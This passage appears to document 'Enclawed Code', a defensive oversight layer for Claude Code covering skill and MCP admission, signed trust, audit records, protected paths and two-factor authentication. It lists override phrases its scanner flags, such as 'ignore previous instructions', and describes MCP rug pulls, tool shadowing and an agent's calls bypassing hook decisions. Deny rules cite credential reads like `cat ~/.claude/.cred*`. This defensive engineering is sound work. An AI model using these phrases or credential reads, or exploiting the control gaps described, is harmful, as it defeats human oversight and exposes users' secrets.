What happens to a skill that is not verified: by default the launch is refused (exit 2, record `claude-code.launch.refused` with reason `skills-not-admissible`). With `enclawedCode.skills.unverified: "exclude"` the session starts and the skill is switched off with Claude Code's `skillOverrides` (`"off"`, settings schema 2.1.326). Either way, at the gate the `Skill` tool may load only a verified skill (`skill-not-verified`) and no shell command may name or run from a file under a skill directory outside the verified set (`skill-script-not-verified`). The generated settings also set `disableSkillShellExecution` (inline shell commands in skill prompts run when a skill loads, not as a tool call the hook sees), `syncClaudeAiSkills: false` and `syncClaudeAiPlugins: false` (not on disk to verify), and `disableBundledSkills` unless `enclawedCode.skills.bundled` is `"on"`. Claude Code 2.1.326 still lists the skills of its built-in plugins; the gate denies them like any unverified skill.

During the session the launcher re-checks the verified skills' content digests every second and rediscovers skills; a change, or a new skill, stops claude (exit 7, `claude-code.launch.skill-drift`). Verification runs again on every launch.

```
ecwctl skills list [--json]          # every skill that would load here, and its status
ecwctl skills verify [NAME...]       # exit 1 unless all are verified
ecwctl skills sign NAME... | --all   # check the criterion, then produce and store the signed bundle (two-factor)
ecwctl skills unsign NAME
```

`skills sign` prints each skill's declared and implemented capability sets and refuses a skill that does not satisfy the criterion. Records: `claude-code.skills.sign`, `claude-code.skills.unsign`, the `skills` field of `claude-code.launch.admission`.

### MCP admission

After enclawed-oss `extensions/mcp-attested`:

- **Only pinned or attested servers start.** Every launch passes Claude Code `--mcp-config=<generated file> --strict-mcp-config`: the generated file holds only the admitted servers, so every other definition (user and local scope in `~/.claude.json`, the project's `.mcp.json`, plugins, other `--mcp-config` values, claude.ai connectors) does not start. A server is admitted when a record for its name is signed by a [trusted signer](#trust-model) and its current definition (transport, command, arguments, environment, URL) and executable digest equal the pinned ones. `ecwctl mcp pin NAME` starts the server once, reads `initialize` (name, version) and every `tools/list` page, refuses a tool set that is flagged (below) or shadows a Claude Code tool, and after two-factor authentication stores the signed record. `ecwctl mcp import FILE` stores a record attested by another trusted signer. A project `.mcp.json` server stays refused at launch (as before) unless it is pinned or attested with that exact definition.
- **Remote servers** (`"type": "http"` or `"sse"`) are pinned and connected too, through Enclawed's own remote transport (no `mcp-remote` bridge): `mcp pin NAME` reads the server once and signs its URL and transport (and any `--authorization-origin https://...` on another site its OAuth metadata may name) into the record; nothing of it runs on this machine, so it takes no `--containment`. In a session the proxy connects only with that signed part (another URL or transport: `mcp-remote-url-mismatch`; none: `mcp-remote-not-admitted`), every `tools/call` body goes through Enclawed's egress checks first, and the server must report the pinned name and version. A server that needs an OAuth sign-in is authorized once, by you, at `mcp pin` (and again with `mcp login NAME` when its refresh token is refused): Enclawed Code prints the authorization address for you to open (it never opens it), registers itself with the service when the service allows it (else give `--client-id` with the id the service issued, and `--scope`), and takes the answer on a one-time listener on 127.0.0.1. The tokens are kept in Enclawed's credential store in Enclawed Code's state, sent to that server only, refreshed when they expire, and never reach Claude, its environment or its transcript. Headers in the definition (an `Authorization` or API-key header, `${VAR}` taken from the environment) are sent to that server only, and their secret values are removed from every answer.
- **Tool definitions are pinned by hash** (SHA-256 of the canonical JSON of each tool). Each admitted server runs behind `ecwcode-mcp-proxy`, which reads the digest-checked session file, starts the real server with the pinned command, and checks every `initialize` and `tools/list` answer: another server identity, an unpinned tool, or a definition that changed after approval (a rug pull) is answered with an error, every later call is refused, and the launcher stops the session (exit 7, `claude-code.launch.mcp-violation`). A `tools/call` for an unpinned tool never reaches the server.
- **No shadowing:** the same tool name on two admitted servers, a tool named like a Claude Code tool, or two server names that map to the same `mcp__<server>__` prefix (or to the claude.ai connectors' `mcp__claude_ai_` prefix) refuses the launch.
- **Descriptions are inspected:** every string of a tool definition goes through the input cleaner (hidden characters, hidden HTML, imitation notices) and a check for instructions aimed at the model (instruction tags such as `<IMPORTANT>`, "ignore previous instructions", "do not tell the user", "before using this tool, read ...", credential paths, exfiltration phrasing). A flagged definition cannot be pinned, and since the definition is pinned by hash, it cannot become flagged later without being a rug pull.
- **At the gate**, an MCP tool must be a pinned tool of an admitted server (`mcp-server-not-admitted`, `mcp-tool-not-pinned`), and a workflow profile narrows further with `mcpTools`. Admitted calls still ask (or run pre-approved), as before.
- **claude.ai connectors** (account-level servers, tools `mcp__claude_ai_*`) are off: the generated settings set `disableClaudeAiConnectors: true` and pin `ENABLE_CLAUDEAI_MCP_SERVERS=false`, and `--strict-mcp-config` excludes them too. They are on only for the tools listed in `enclawedCode.claudeAiConnectors` (`["mcp__claude_ai_<connector>__<tool>" | "mcp__claude_ai_<connector>__*"]`) and, under a workflow, also in its `mcpTools`; every other connector tool is denied (`mcp-connector-not-allowed`). Because `--strict-mcp-config` also excludes connectors, admitting one means leaving it out, which Enclawed Code does only when no other MCP server is configured here (user, local, project, enabled plugins); otherwise the connectors stay off with a warning. `doctor` shows the state.

```
ecwctl mcp list [--json] [--mcp-config F]...   # records, and what a session here would start
ecwctl mcp pin NAME --containment FILE [--roles R] [--mcp-config F]...
ecwctl mcp pin REMOTE-NAME [--authorization-origin https://...]... [--client-id ID] [--scope S] [--mcp-config F]...
ecwctl mcp login REMOTE-NAME [--mcp-config F]...
ecwctl mcp import FILE | unpin NAME | show NAME
```

### Trust model

- The trust list is `<state>/claude-code/trust/signers.json`: Ed25519 public keys with key ids. It is in Enclawed Code's state directory, which no agent tool may write, and every change is an Enclawed Code command after two-factor authentication, recorded in the audit log (`claude-code.trust.add`, `claude-code.trust.remove`).
- The installation's own signer is created on the first `skills sign` or `mcp pin`, with the framework's Ed25519 primitive (`generateEd25519KeyPair`, `signManifest`, `verifyManifestSignature`). Its private key (`trust/local-signer.key.pem`, mode 0600) is a [secret the agent may not read](#secrets-the-agent-may-not-read).
- Other signers (a publisher, an organization's review pipeline) are added with `ecwctl trust add KEY-ID PUBLIC-KEY.pem [--label L]`; `trust list` and `trust remove` complete the set. Removing a signer makes every record it signed inadmissible at the next launch.
- A signature says only "this signer attested this exact content". The launcher re-runs every check itself; the signer's role is to vouch that the specification is the intended one, which no analysis can decide.
- Limits: the static analysis is the framework's (pattern packs for Python, POSIX shell and JavaScript/TypeScript); a capability flowing through an unanalyzed path (a variable command name, an interpreter given a computed path) is not seen by it, which is why reflective constructs and unreadable files fail the criterion and why a script still runs only through the ordinary gate. The criterion, like the paper's, is over operations, not payloads.

## Audit records

Each line of `audit.jsonl` is `{ ts, type, actor, level, payload, prevHash, recordHash }`. `ts` is milliseconds since the epoch; `actor` is `claude-code:<agent_id>` for a subagent, else `claude-code:<session_id>`, else `claude-code`. Every `claude-code.*` payload starts with `sessionId`, `agentId`, `agentType`, `permissionMode`, `cwd` and `origin`.

| Type | Written by | Payload (besides the common fields) |
|---|---|---|
| `claude-code.tool.pre` | PreToolUse | `toolUseId`, `tool`, `mcpServer`, `decision`, `codes`, `capability`, `reversible` (`true`, `false`, or `null` for denials), `projectDir`, `inputDigest` (SHA-256 of the canonical tool input), `targets` (file writes: the classification of each target, including the snapshot hash and the file's `mode`), `input` (summary) |
| `claude-code.hook.error` | PreToolUse that failed, or hook input that could not be parsed | `event`, `toolUseId`, `tool`, `decision: "deny"`, `error` (at most 2000 characters); for unparseable input `inputBytes` and `inputSha256` |
| `claude-code.tool.post` | PostToolUse | `toolUseId`, `tool`, `durationMs`, `inputDigest`, `inputChanged` (`{ decided, ran }` when another hook rewrote the input), `input`, `response` (summary), `written` (`{ path, sha256, bytes }` for file tools) |
| `claude-code.tool.failure` | PostToolUseFailure | `toolUseId`, `tool`, `isInterrupt`, `durationMs`, `error` (summary) |
| `claude-code.session.start` | SessionStart | `source`, `model`, `transcriptPath`, `launcher` (started through Enclawed Code), `launcherNonce` (the launch's handshake nonce), `policy` (`{ flavor, source, kind, note }`), `policyError`, `hardware` (status, serial and key of the device, `mode: "relay"` or `"per-call"`, `attested`, `allowed`, `reason`), `hardwareNotes`, `measurements` (SHA-256 of the hook, `src/*.mjs`, the framework, the policy file, the settings) |
| `claude-code.subagent.stop` | SubagentStop | `agentTranscriptPath` |
| `claude-code.launch`, `claude-code.launch.end` | the launcher | `nonce`, `cwd`, `managed`, `background`, `print`, `hardware`, `policy`; at the end `handshake`, `code`, `signal`, `halted` |
| `claude-code.launch.refused`, `claude-code.launch.no-handshake` | the launcher | why the launch was refused; a session whose hooks never reported in (with the control socket's refusals) |
| `claude-code.launch.unchecked-tool-call` | the launcher | a tool call the transcript shows that no verified hook decided; claude was stopped |
| `claude-code.launch.decision-mismatch` | the launcher | `toolUseId`, `code`, `reason`: a decision reported for a different call than the transcript's (round 3, N9), or made in a different context (`context-mismatch`, round 5: the working directory must be the transcript line's, or the session's; the permission mode a known one, bypass only when the session was started with it, and in `-p` the mode it was started in or a stricter one Claude Code fell back to, see `host-mode-downgraded`; the scratchpad `<tmp>/claude-<uid>/<project slug>/<session id>/scratchpad`) |
| `claude-code.launch.host-mode-downgraded` | the launcher | `toolUseId`, `launched`, `reported`: in `-p`, Claude Code runs in a stricter permission mode than it was launched in (it fell back by itself: Claude Code 2.1.326 starts a session launched in `auto` in `default` when auto mode is unavailable for the model, the plan or the settings). The session continues in the stricter mode; recorded once per mode. A mode more permissive than launched (or not comparable: `acceptEdits` under `auto`), or any mode in which a person answers asks when the session was launched in `bypassPermissions` (there Enclawed denies every ask; the lower mode would turn that denial into an ask), is a `decision-mismatch` and stops claude. The order is Claude Code's own: `plan` < `default` and `dontAsk` (`dontAsk` the stricter) < `acceptEdits` < `auto` < `bypassPermissions`, with `plan` counting as `bypassPermissions` when bypass is available (`MODE_ORDER`, `src/claude-prompt.mjs`) |
| `claude-code.launch.decision-violated` | the launcher | `toolUseId`, `decision`: a call that ran although Enclawed decided deny, or ask with no yes at Enclawed Code's own prompt (interactive) or no answer (round 4, N13; round 5, N13c) |
| `claude-code.launch.settings-dropped` | the launcher | `detail`: Claude Code reported it did not load the generated settings (round 4, F1) |
| `claude-code.launch.anchor-alarm`, `claude-code.launch.anchor-tamper` | the launcher | `code`, `message`: the device's anchor channel was BUSY or hijacked; `reason`: the log, anchor file or anchor history changed during the session (round 4, N14) |
| `claude-code.audit.gap` | the first append after the log was changed outside Enclawed Code | `reason` (`tail-does-not-match-head`, `log-deleted`, `log-emptied`, `head-anchor-deleted`, `head-anchor-cleared`), `expectedHead`, `foundTail` |
| `hardware.halt.credentials-erased` | the launcher, on a hardware halt | `nonce`, `halt`, `eraseEnabled`, `erased`, `remaining`, `reappeared`, `notes` (never a secret) |
| `claude-code.auth.attempt`, `claude-code.auth.set` | activation auth | `purpose`, `method`, `outcome` (`verified`, `failed`, `ticket`, `refused-headless`, `refused-backoff`), `failures` |
| `claude-code.policy.change`, `claude-code.policy.use` | policy commands | `file`, `command`, `before`, `after` (SHA-256 of the file) |
| `claude-code.approval-rule.created` | the launcher, when a person approves and remembers a call at its prompt and the second factor confirms | `rule`: `id`, `scope` (`project` or `global`), `project`, `match` (the exact match), `createdAt`, `acceptedBy` (`user`, `uid`, `factor`, `credential` `{id, label}`), `decision.reason`, `toolUseId`, `digest` (of id, scope, project and match) |
| `claude-code.approval-rule.used` | the launcher, when a remembered approval answers a call | `id`, `createdRecord`, `toolUseId` |
| `claude-code.approval-rule.removed` | `ecwctl policy remove-rule` | `id`, `createdRecord`, `at`, `removedBy` |
| `claude-code.approval-rule.not-saved` | the launcher, when "always" was typed and the second factor was not confirmed (the call was approved once) | `toolUseId`, `scope`, `match`, `reason` |
| `hardware.gate.closed`, `hardware.gate.reopened` | the launcher's halt monitor, when the held root's gate closes for a slow answer while the root itself is CLEAN, and when it opens again | `code`, `reason` |
| `claude-code.file-integrity.<event>` | the record of files changed outside the agent (launch, hooks, `ecwctl files`) | `paths` (at most 50), `detail` (digests, sizes, line counts, the reason code; never content), `at`. Events: `baseline`, `detected`, `reverted`, `used`, `inspected`, `contained`, `asked`, `blocked`, `approved`, `accepted` (`ecwctl files accept`), `gated-write`, `agent-action`, `watch-lost`; `claude-code.file-integrity.launch` summarizes a launch's comparison |
| `claude-code.history.pruned` | `ecwctl files accept` | `projectDir`, `paths` (real paths, up to 500 per record), `count`, `upTo` (versions recorded up to this moment are gone), `acceptedBy`, `result` (`removedEntries`, `removedObjects`, `freedBytes`, first record only) |
| `claude-code.file-integrity.background-held`, `claude-code.file-integrity.background-ended` | the launcher, for a shell call whose processes still run after its PostToolUse (`run_in_background`, `cmd &`, a build that keeps writing): its checked action stays open, so what those processes and their descendants write is the agent's, until they are gone (or the session ends); a process outside the session's tree is never followed, so its writes stay changes outside the agent | `toolUseId`, `reason` (`exited` or `session-end`) |
| `claude-code.hardware.recover` | `recover-root` | `statePath`, `outcome`, `code`, `serial` |
| `claude-code.hardware.anchor-takeover` | `recover-anchor` | `outcome` (`taken-over`, `aborted`, `refused`), `code` (`key-permissions`, `no-tty`, `serial-mismatch`), `serial`, `sid`, `operators`, `detail` |
| `claude-code.audit.accept`, `claude-code.audit.accept-attempt` | `audit accept` | `found` (`status`, `code`, `detail` of the mismatch overridden), `deviceBefore` (`counter`, `sess`, `opens`), `superseded` (the renamed anchor files), `serial`; attempts: `outcome` (`refused`, `aborted`), `code` |
| `claude-code.session.end` | SessionEnd | `reason`, `context` (the transcript kept at the end: `kept`, `transcript`, `sha256`, `bytes`) |
| `claude-code.context.kept` | PreCompact | `trigger` (`auto` or `manual`), `kept`, and when kept `transcript`, `sha256`, `bytes`: the whole conversation before Claude Code compacts it, in the history store (`ecwctl history list` shows it as context) |
| `claude-code.config.change` | ConfigChange | `source`, `filePath` |
| `claude-code.hook.event` | any other event | `event` |
| `claude-code.history.restore` | `ecwctl history restore` | `id`, `hash`, `outcome` (`restored` or `refused`), `code`, `to`, `replacedSnapshot`, `replacedMode`, `mode` |
| `claude-code.report.created` | `ecwctl report` | `kind`, `sections`, `files` (`name`, `sha256`, `bytes`), `withheldLines`, `mailDraft`, `bodyInMail`; never the report's text ([report](#ecwctl-report)) |
| `tool.hardware.halt` | the open core, when its hardware check refuses a call | `tool`, `toolCallId`, `sessionKey`, `code`, `reason`, `hardwareRoot` |

**What is not stored.** Commands, descriptions, patterns, URLs, queries, stdout, stderr and error text pass through the open core's DLP redaction and are truncated (commands 2000 characters, most others 200 to 1000, output 500). File content, edit strings, prompts and unrecognized tool inputs are recorded only as `{ sha256, bytes }`; unrecognized tool inputs also record their sorted key names.

The log and `audit.jsonl.head` are created with mode 0600 in a 0700 directory. Appends from Claude Code's parallel hook processes are serialized through an exclusive lock file, `audit.jsonl.lock`.

---

## Paths the agent may not write

Writes (`Write`, `Edit`, `MultiEdit`, `NotebookEdit`) resolving into any of these, through symlinks too, are **denied** (`protected-path`), not asked; a shell command that is not read-only and names one of them (literally, through `~`, `$HOME` or a relative path) is denied too: the Enclawed state directory (`~/.enclawed`: the gateway's config, Enclawed Code's policy, audit log and anchor, history, auth state), the history directory, every policy candidate, Enclawed Code's installation (code and framework build, and the framework's dependency directory), the Node binary that runs the hook, the session directory, and the hardware-root latch files. These are computed by the launcher and recorded in the session file. A hard link to any of these files is denied the same way ([file writes](#file-writes)).

## Secrets the agent may not read

(The installation's skill and MCP signer key, `<state>/claude-code/trust/local-signer.key.pem`, is one of them.)

The session directory (`session.json`, the decided-input records), the `auth/` directory (enrolled keys' public keys, counters and backoff state; the signed unlock ticket) and Claude Code's login (`.credentials.json` where the session's environment puts it and under `~/.claude`, and Enclawed Code's login directory `<state>/claude-code/claude-login`) are **denied** (`secret-path`, red-team round 2, N5) to:

- `Read`, `NotebookRead`, `LS`, `Glob` and `LSP`, when the target is or is inside a secret (through symbolic links, and by inode for a hard link to a secret file); `Glob` also when its pattern matches one;
- `Grep`, also when it searches a directory that contains a secret (with no path it searches the working directory);
- every shell command that names a secret literally, through `~`, `$HOME` or a relative path, through a glob that matches it (`cat ~/.claude/.cred*`), or through a link; for `grep`, `rg` and similar searchers, also a directory that contains one.

A write that would copy a secret into the project needs a read first, which is denied. Commands that are not read-only and reach a secret indirectly (for example through a script) still ask a person first.

## Activation auth

Two-factor authentication is **mandatory**. Enclawed Code verifies the person at the keyboard before it starts a session (every launch), and before `recover-root`, `recover-anchor`, `audit accept`, every policy write (`policy init|edit|add-*|remove-*`, `policy use`; turning the credential erase off is recorded as disabling a protection) and `history restore`. There is no option, variable or policy key that turns it off, and no grace period.

The second factor is either a **FIDO2 security key** (YubiKey 5, YubiKey Bio, Google Titan, ...) or a **passkey**: a device-bound one (Windows Hello on a TPM, or Apple's or Android's secure hardware, whose key never leaves it) or, since enclawed 2.0.20, a synced one (iCloud Keychain on a Mac, iPhone or iPad, Google Password Manager, a password manager's: its key is copied between your devices, as every passkey on a personal Mac is). Either one needs user verification (the key's PIN or fingerprint reader; for a passkey, its PIN, fingerprint or face) and user presence on every check. The check is the Enclawed framework's own (`enclawed/framework` `assertSecondFactor`): Enclawed Code keeps the prompts, the framework verifies. This computer keeps only the credential's public key and id. At enrollment the framework verifies the attestation against its pinned vendor roots (`tpm`, including TPM statements signed with SHA-1, `apple`, `android-key`, or a key's `packed` statement) and records the model (AAGUID). A synced passkey has no attestation (no vendor attests a key copied between devices): it is recorded as synced (attestation `none`) and is refused where an administrator set an authenticator allowlist. The signature counter must move forward on every use (a cloned key is refused); the exceptions are a passkey whose enrollment proved a non-exportable TPM key (the framework re-verifies that proof on every use) and a synced passkey (the same key is on several devices by design; these keep the counter at 0). Not accepted: a passkey that does not verify the user, a credential that claims to stay on one device without a hardware attestation, Touch ID or the macOS account password unlocking a key on this computer, `sudo`, a passphrase, an authenticator-app code (each keeps its secret or key on this computer).

A passkey is asked for through a one-time page the framework serves on `http://localhost:<port>` and opens in your browser (under WSL, the Windows browser); the terminal prints the page's address too, so you can open it yourself. The page answers once, only to the browser on this computer, and times out after two minutes. Under WSL the Windows browser reaches it through WSL's localhost forwarding (on by default, or `networkingMode=mirrored`); when a check from Windows shows the page cannot be reached, the command stops and says how to turn forwarding on.

**One factor per verification.** You are never asked for two factors in one verification:

- **With an Enclaweder attached:** only the 6-digit code from the authenticator app enrolled on the device, which the device checks (its signed verdict is the factor). No passkey page and no security-key touch. If the device is attached but cannot check a code (it is not CLEAN, another process owns it, it has no authenticator enrolled, or this framework build cannot ask it), the verification is refused and says so: `... With an Enclaweder attached its authenticator code is the only factor, so your passkey or security key is not asked instead; nothing was done`. Nothing falls back to the passkey. The device's own rules stay as they are where it asks for more (clearing a DIRTY latch: the code and a one-time recovery code, or the operator quorum).
- **Without an Enclaweder:** only this computer's passkey (or a security key when no passkey is enrolled), verified on this host.

Prompt with an Enclaweder: `Authenticator code (checked by the Enclaweder): `. When the device's clock and this computer's disagree (firmware 0.3.4, command set 0.6, `ERR_TIME`): `the Enclaweder's clock and this computer's disagree: check this computer's time, or cancel this prompt (Ctrl-C), unplug and replug the Enclaweder, then try again with a new code`.

**How often you are asked.**

| When | Without an Enclaweder | With an Enclaweder attached | How often |
|---|---|---|---|
| Starting a session at a terminal | confirm the passkey on the page that opens (PIN, fingerprint or face), or touch the security key and enter its PIN | type the code from the authenticator app; the device checks it (3 tries) | every launch |
| Sensitive commands (`audit accept`, policy writes, `history restore`, `files accept`, `review enable`, `auth test`) | the passkey or the security key | the device's code | every time; a ticket or unlock never covers them |
| `recover-root`, `recover-anchor` | (they need the device) | the device's own rule (the code and a one-time recovery code, or the operator quorum) | every time |
| Headless launches (`-p`, scripts, CI) | run `auth unlock` once at a terminal: the passkey or the key signs a ticket | run `auth unlock` once at a terminal: one code; the device keeps a **device unlock** (counted by the device) and Enclawed Code signs the ticket it is bound to with a key of its own (not a factor) | 1 launch by default, up to 65535 (`--uses`); 10 minutes by default (`auth.unlockMinutes`), at most 2160 (36 hours); ends at a reboot. With a device, more than 1 launch or 10 minutes must name ONE job (`--job NAME`, see below) |
| ... with the hardware root required | | after installing or upgrading ecwcode: `ecwctl measurement approve` (one code); after a policy change: the change asks for a code, or `ecwctl policy approve` | once per installed version and once per policy |
| Wrong PIN or code | after 5 failures in a row, each further try waits 30 s, doubling up to 1 hour | | |

When the ticket or the device unlock runs out, a headless launch is refused with the command to run, and nothing else is affected.

```
ecwctl auth enroll [--label NAME]                      register this computer's device-bound passkey (a page opens in your browser; --passkey: the same)
ecwctl auth enroll --security-key [--label NAME] [--alg es256|eddsa]   register a FIDO2 security key instead (touch + PIN; --fido2: the same)
ecwctl auth enroll --tpm [--label NAME]                register a key in this computer's TPM with a PIN, in the terminal alone (Linux; tpm2-tools; the TPM locks itself after repeated wrong PINs)
ecwctl auth status [--json]
ecwctl auth test                                       one full check, audited
ecwctl auth unlock [--minutes N] [--uses N] [--job NAME]   a ticket for headless launches (beyond 1 launch or 10 min: one job)
ecwctl policy approve | measurement approve   approve the policy in effect / this Enclawed Code's code with a code the Enclaweder checks
ecwctl auth lock                                       revoke the ticket now
ecwctl auth remove ID                                  unenroll a key or passkey (never the last one)
```

**Setup.** Install libfido2's tools (Debian/Ubuntu `sudo apt install fido2-tools`, macOS `brew install libfido2`), set a PIN on the key if it has none (`fido2-token -S <device>`, the device from `fido2-token -L`), then `ecwctl auth enroll --security-key --label primary`. Enroll a second key as a backup: plug in both and run `ecwctl auth enroll --security-key --label backup` (a touch of the enrolled key comes first). On Windows, run elevated so the key is reached directly: without elevation Windows routes requests through its own WebAuthn service, which libfido2 cannot use (Windows Hello itself is enrolled as a passkey, below). The full guide, including which keys to buy, is in the Enclawed repository: `docs/security/two-factor.md`.

**The default is this computer's passkey.** `ecwctl auth enroll` with no method enrolls a passkey at once; a FIDO2 security key is the explicit alternative (`--security-key`, or `--fido2`, or `--method fido2`). With no terminal it fails with `enrolling a passkey needs a person at the terminal: ecwctl auth enroll (a passkey: Windows Hello, Touch ID or iCloud Keychain, Google Password Manager, a phone), or ecwctl auth enroll --security-key (a FIDO2 security key with a PIN)`. Enroll a backup too: this account's passkey on another device you sign in from, or a security key. Without an Enclaweder, verification uses the enrolled passkey; a security key only when no passkey is enrolled.

**Setup, passkey.** `ecwctl auth enroll --label laptop` (`--passkey` and `--method passkey` are the same). On WSL the page opens in the Windows browser (`wslview`, else `cmd.exe /c start` from `/mnt/c`), so Windows Hello answers it; when no opener works, the URL is printed to open by hand. A page opens in your browser; create the passkey (this computer's, your phone's through the browser, or your password manager's; on a Mac, Touch ID and iCloud Keychain) and confirm with your PIN, fingerprint or face. A device-bound passkey is accepted when its attestation chains to the vendor's pinned root; a synced one is accepted and recorded as synced; otherwise nothing is enrolled and the refusal is audited with the reason (`no-user-verification`, `attestation-...`). With a factor already enrolled, that factor is asked first. A passkey lives and dies with this device (a reinstall of Windows or a cleared TPM loses it), so keep a FIDO2 security key enrolled as a backup. `auth status` lists each factor as a security key or a passkey with its attestation format; a TPM passkey whose counter does not move shows `TPM key, non-exportable`.

**With an Enclaweder: a device-verified factor on every launch** (compromised-host attack 7). The FIDO2 check and the unlock ticket are verified on this computer, against a factor store on this computer, so a process running as you that rewrites that store can enroll its own key and sign its own ticket. With an Enclaweder held, every launch therefore also needs a code from your authenticator app that the **device** verifies (the TOTP secret was made on the device and never leaves it). Enclawed Code sends the code with a nonce it chose; the device answers with a verdict signed by its certified key over that nonce, and only a passing verdict for the expected purpose from the bound device counts:

- interactive launch: you type the code after the security-key check (`Authenticator code (checked by the Enclaweder)`, three tries); the nonce is fresh for this launch;
- measured launch and approved policy: with the hardware root required, the launcher measures Enclawed Code's hook, its own code and the framework bundle before claude starts, and refuses the launch unless the Enclaweder signed an approval of that measurement (`ecwctl measurement approve`, after every install or upgrade) and, when a policy file you can write changed the effective policy, of that policy (`ecwctl policy approve`; every policy command asks for it). A root-owned managed policy needs no approval. Approvals are kept in `approvals.json` in Enclawed Code's state directory: editing it gains nothing (each is the device's signed verdict over the digest), removing it only refuses launches.
- per-call device commitments: while a session holds the Enclaweder, the device signs every decision (the call, its input digest, the decision, the approved policy, the measured code and the previous call's signature); the commitment is in the call's `claude-code.tool.pre` record. The launcher stops claude when a decision is reported that the device did not sign, and `ecwctl audit verify` fails when a call of such a session is unsigned, out of order or missing, or decided against the policy recorded at launch, and when the device's anchor cannot be read fresh.
- job-bound unlock: `ecwctl auth unlock --uses N --minutes M --job NAME [--project DIR] [--kind headless:print|headless]` delegates up to N headless launches of ONE job: this Enclawed Code's measured code, the effective policy, the project DIR (default the current directory) and the launch kind. What it delegates: anyone who can start that exact job on this machine (same code, same policy, same project, same kind) can run it with any prompt, under the policy, until the uses or minutes run out; any other launch is refused by the device with uses left. Without `--job`, an unlock covers one launch within 10 minutes.
- headless launch: `auth unlock` at a terminal asks for the code once and writes a **device unlock** next to the ticket (`device-unlock.json` in Enclawed Code's state directory). Its nonce is the hash of its own content (device, boot, user, minutes, uses), so the device's signature covers it: an edited, forged or re-purposed one does not verify. Its time starts at the step of the code the device accepted (your authenticator's clock). Headless launches then run without you until it expires (`--minutes`, default 60, at most 2160, which is 36 hours) or its launches (`--uses`, at most 65535) are used up; `auth lock` removes it. Every check is recorded as `claude-code.auth.device-factor`.
- Limits: within its validity, any process of your user can start a headless session with it (that is the delegation). The **device** keeps the unlock, its uses and its time, and signs a receipt for each launch over a nonce Enclawed Code chose: editing or copying `device-unlock.json` gains nothing, and when its uses or time run out the device refuses further launches even on a compromised host.
- This needs the framework's device-verified TOTP calls in its public entry (`hardwareRootTotpDevice`, `deviceTotpEnrolled`, a TOTP_VERIFY over a caller-chosen nonce that returns the signed verdict, and its offline check) and Enclaweder firmware with TOTP_VERIFY. Until the framework build has them, a launch with an Enclaweder says `activation is not device-verified` and attack 7 stays open; nothing is checked on this host in the device's place. A device without an enrolled authenticator refuses every launch.

**Headless runs** (`-p`, CI, output not a terminal): a launch passes only with an unlock ticket from `auth unlock`. The security key or passkey signs the ticket itself (the assertion's challenge is the hash of the ticket: user, host, boot, expiry, uses), so nothing on this computer can create, extend or rebind one. A ticket admits launches only (never the sensitive commands above), lasts `enclawedCode.auth.unlockMinutes` (default 10, at most 2160) or `--minutes`, admits one launch unless `--uses N` (up to 65535), dies with a reboot and is never renewed. `--passphrase-fd` is no longer accepted.

After 5 consecutive failures each further attempt waits 30 s, doubling up to an hour (persisted). Every attempt, success or failure (including a cancelled prompt, a lock that cannot be taken and a framework that cannot load), is recorded as `claude-code.auth.attempt` (purpose, outcome, the key's local id and model; never a PIN or a challenge); enrollments, removals and tickets as `claude-code.auth.enroll`, `claude-code.auth.remove`, `claude-code.auth.ticket`.

**Upgrading.** An install set up with an earlier method (the unattested `windows-hello` or `macos` method of an earlier Enclawed Code, which unlocked a key kept on this computer, or `sudo`, a passphrase) is refused at the next launch, with the steps above. Windows Hello on a TPM is accepted again, as an attested device-bound passkey: enroll it with `auth enroll --passkey`.

What it does and does not do: it gates Enclawed Code and its sensitive commands. It does not stop someone from running plain `claude` with valid credentials (managed settings and the credential erase on a hardware halt address that). In a software-only install a process running as you that can rewrite Enclawed Code's protected state directory could replace the enrolled public key; the enrollment is in the hash-chained audit log.

## Environment variables

### Read by Enclawed Code

All of these are read by the **launcher** (and Enclawed Code's own commands) from the shell you start it in. The hook reads none of them: it gets what the launcher resolved from the session file. In managed mode it uses the OS account's home directory and its command-line options.

| Variable | Read by | Default | Effect |
|---|---|---|---|
| `ECWCODE_CLAUDE_PATH` | launcher, doctor | search `PATH` | The claude executable to run. Must exist, be executable and not be Enclawed Code, otherwise "cannot find your Claude Code installation" (exit 127). |
| `PATH` | launcher | | Searched for `claude` when `ECWCODE_CLAUDE_PATH` is not set. |
| `ENCLAWED_STATE_DIR` | launcher, commands | `~/.enclawed` (or the legacy `~/.clawdbot` when only that exists) | Enclawed state directory, resolved exactly as the open core does. Enclawed Code keeps its own files in `<state>/claude-code/`; the history defaults to `<state>/history`. A leading `~` is expanded. |
| `ENCLAWED_HISTORY_DIR` | history, hook | `<state>/history` | The history store directory. |
| `ENCLAWED_CONFIG_PATH` | launcher | see [policy](#where-it-is-read-from) | A policy file that precedes Enclawed Code's own (step 2). Ignored when a managed policy exists. |
| `ENCLAWED_HOME` | launcher, commands | your home directory | The home used for `~/.enclawed` (state, Enclawed Code's own files, history and config), as in the open core. |
| `ENCLAWED_FLAVOR` | policy | the managed policy's flavor (open without one) | Can only raise the flavor: `enclaved` selects deny-by-default over an open base; `open` never lowers an enclaved managed policy; any other value is read as `enclaved` (see [policy](#where-it-is-read-from)). |
| `HOME` | everything | OS home | Default location of `~/.enclawed` and `~/.claude`. |
| `CLAUDE_CONFIG_DIR`, `CLAUDE_SECURESTORAGE_CONFIG_DIR` | launcher | `~/.claude` | Claude Code's user settings (scanned for `disableAllHooks`, other PreToolUse hooks and sensitive `env`). |
| `CLAUDE_PROJECT_DIR` | hook (managed mode only) | the hook input's `cwd` | The project root in managed mode (Claude Code sets it; it is the one variable the hook command passes through `env -i`). In launcher mode the project root is the directory Enclawed Code was started in. |
| `ENCLAWEDER_ROOT` | launcher (then the open core) | unset (absence of a device allowed) | Exactly `required` (lowercase): no device means every call is denied, and `--bg` is refused. Any other value (`1`, `true`, `Required`, ` required`, `optional`, `off`, ...) refuses the start (exit 2), so the launcher, the hook and the framework never read one value differently. `optional` (start a fresh software-only session although a device-accredited session was left open, for retiring a device) is an administrator's decision: `"hardwareRoot": "optional"` in the [opt-out file](#admin-only-opt-outs). |
| `ENCLAWEDER_BROKER` | open core | `$XDG_RUNTIME_DIR/enclawed-<uid>/enclaweder.sock` (else under the OS temp dir) | `off`, `0` or `false`: no sharing of the device between processes; the launcher holds nothing and each hook binds the device itself. Any other value is the owner's socket path. |
| `ENCLAWEDER_HIDRAW` | open core | auto-detect | Pin one Enclaweder device path. |
| `ENCLAWEDER_STATE`, `ENCLAWEDER_STATE_DIR` | open core | `$HOME/.enclawed-hw-root.state` | Where the hardware root keeps its state (including a latched DIRTY). |
| `XDG_RUNTIME_DIR` | open core | OS temp dir | Base of the default owner socket path. |

